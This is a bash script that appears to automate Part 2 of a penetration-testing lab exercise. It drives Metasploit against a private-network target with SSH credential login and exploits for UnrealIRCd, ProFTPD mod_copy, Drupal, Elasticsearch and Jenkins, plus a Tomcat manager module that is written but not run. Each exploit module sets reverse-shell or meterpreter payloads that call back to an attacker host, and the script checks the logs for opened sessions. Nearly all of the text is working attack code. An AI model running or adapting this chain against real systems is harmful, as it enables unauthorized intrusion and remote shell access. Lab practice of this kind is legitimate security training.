#!/bin/bash
# Kali: the six Part 2 modules, one Metasploit console per module so that a crash in one cannot take the rest.
set -u
T=192.168.175.135
L=192.168.175.131
D=/tmp/p2
mkdir -p $D; rm -f $D/*.log $D/*.rc

mkrc() { cat > "$D/$1.rc"; }

mkrc ssh_login <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
use auxiliary/scanner/ssh/ssh_login
set USERNAME vagrant
set PASSWORD vagrant
set STOP_ON_SUCCESS true
set CreateSession true
run
sleep 5
sessions -l
exit -y
RC

mkrc unreal <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/unix/irc/unreal_ircd_3281_backdoor
set PAYLOAD cmd/unix/reverse
set RPORT 6697
run
sleep 15
sessions -l
exit -y
RC

mkrc proftpd <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/unix/ftp/proftpd_modcopy_exec
set PAYLOAD cmd/unix/reverse_bash
set RPORT 21
set SITEPATH /var/www/html
run
sleep 15
sessions -l
exit -y
RC

mkrc drupal <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/http/drupal_drupageddon
set PAYLOAD php/meterpreter/reverse_tcp
set RPORT 80
set TARGETURI /drupal/
run
sleep 20
sessions -l
exit -y
RC

mkrc elastic <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/elasticsearch/script_mvel_rce
set PAYLOAD cmd/unix/reverse
set RPORT 9200
run
sleep 20
sessions -l
exit -y
RC

mkrc jenkins <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/http/jenkins_script_console
set PAYLOAD cmd/unix/reverse
set RPORT 8080
set TARGETURI /
run
sleep 20
sessions -l
exit -y
RC

mkrc tomcat <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/http/tomcat_mgr_upload
set PAYLOAD java/meterpreter/reverse_tcp
set RPORT 8080
set TARGETURI /manager
set HttpUsername tomcat
set HttpPassword tomcat
run
sleep 25
sessions -l
exit -y
RC

for m in ssh_login drupal unreal elastic jenkins proftpd; do
  echo "=== 2.$m ==="
  echo kali | sudo -S timeout -k 15 150 msfconsole -q -n -r "$D/$m.rc" </dev/null > "$D/$m.log" 2>&1
  echo "msf_rc=$? ($m)"
  grep -E "session [0-9]+ opened|Exploit completed|Exploit failed|no session|Auxiliary module" "$D/$m.log" | tail -3
  grep -E "^(uid=|vagrant|root|www-data)" "$D/$m.log" | head -2
  echo
done

echo "=== all sessions across the six consoles ==="
grep -hE "session [0-9]+ opened" $D/*.log
echo "=== END PART 2 ==="
